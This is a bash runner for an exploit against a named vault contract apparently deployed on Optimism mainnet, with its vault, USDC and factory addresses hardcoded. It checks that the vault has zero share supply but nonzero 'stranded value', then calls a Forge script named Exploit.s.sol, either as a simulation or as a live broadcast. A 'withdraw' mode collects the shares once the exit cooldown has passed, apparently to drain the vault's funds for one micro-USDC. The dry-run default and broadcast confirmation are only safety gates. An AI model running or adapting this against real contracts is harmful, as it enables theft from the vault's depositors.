#!/usr/bin/env bash
# EX-07 Chamber Vaults DNY5 (Optimism chain id 10) guarded runner.
# Default: preflight + dry-run simulation (no broadcast).
# Real broadcast requires BOTH: --broadcast AND CONFIRM_BROADCAST=YES.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [ "${1:-}" = "--broadcast" ]; then MODE="broadcast"; fi
if [ "${1:-}" != "" ] && [ "${1:-}" != "--broadcast" ]; then echo "usage: $0 [--broadcast]"; exit 2; fi

: "${RPC_URL:?set RPC_URL to an Optimism mainnet RPC (chain id 10)}"
: "${PRIVATE_KEY:?set PRIVATE_KEY in env (never on command line or in files)}"
ACTION="${ACTION:-deposit}"
DEPOSIT_UNITS="${DEPOSIT_UNITS:-1}"
VAULT="0xA5d8b370578f9E9EEb9Cf7B7fad6cd5Ab7D99a64"
USDC="0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85"
FACTORY="0x5e61a079A178f0E5784107a4963baAe0c5a680c6"

CHAIN_ID=$(cast chain-id --rpc-url "$RPC_URL")
if [ "$CHAIN_ID" != "10" ]; then echo "ABORT: chain id $CHAIN_ID != 10"; exit 1; fi
SENDER=$(cast wallet address --private-key "$PRIVATE_KEY")
PML=$(cast call "$VAULT" "poolManagerLogic()(address)" --rpc-url "$RPC_URL" | awk '{print $1}')
SUPPLY=$(cast call "$VAULT" "totalSupply()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
TFV=$(cast call "$PML" "totalFundValue()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
PRIVATE=$(cast call "$VAULT" "privatePool()(bool)" --rpc-url "$RPC_URL" | awk '{print $1}')
COOLDOWN=$(cast call "$FACTORY" "getExitCooldown()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
BLOCK=$(cast block-number --rpc-url "$RPC_URL")
echo "PREFLIGHT chain=$CHAIN_ID block=$BLOCK action=$ACTION sender=$SENDER"
echo "PREFLIGHT vault=$VAULT pml=$PML supply=$SUPPLY totalFundValue=$TFV private=$PRIVATE cooldown=$COOLDOWN"

if [ "$ACTION" = "deposit" ]; then
  [ "$SUPPLY" = "0" ] || { echo "ABORT: supply is no longer zero ($SUPPLY)"; exit 1; }
  [ "$PRIVATE" = "false" ] || { echo "ABORT: vault is private"; exit 1; }
  [ "$COOLDOWN" = "86400" ] || { echo "ABORT: unexpected cooldown $COOLDOWN"; exit 1; }
  [ "$TFV" != "0" ] || { echo "ABORT: no stranded value"; exit 1; }
  USDC_BAL=$(cast call "$USDC" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "PREFLIGHT senderUSDC=$USDC_BAL required=$DEPOSIT_UNITS"
  [ "$USDC_BAL" -ge "$DEPOSIT_UNITS" ] || { echo "ABORT: sender lacks micro-USDC"; exit 1; }
elif [ "$ACTION" = "withdraw" ]; then
  SHARES=$(cast call "$VAULT" "balanceOf(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  COOL=$(cast call "$VAULT" "getExitRemainingCooldown(address)(uint256)" "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')
  echo "PREFLIGHT senderShares=$SHARES cooldownRemaining=$COOL"
  [ "$SHARES" != "0" ] || { echo "ABORT: no shares"; exit 1; }
  [ "$COOL" = "0" ] || { echo "ABORT: cooldown not elapsed ($COOL s remaining)"; exit 1; }
else
  echo "ABORT: ACTION must be deposit or withdraw"; exit 1
fi

if [ "$MODE" = "broadcast" ]; then
  [ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES to broadcast"; exit 1; }
  echo "BROADCASTING action=$ACTION via RPC_URL (Optimism sequencer; no public mempool)"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --rpc-url "$RPC_URL" --sender "$SENDER" --broadcast -vvvv
else
  echo "DRY-RUN (no broadcast). Forge simulation:"
  forge script script/Exploit.s.sol:Exploit --fork-url "$RPC_URL" --sender "$SENDER" -vvvv
fi
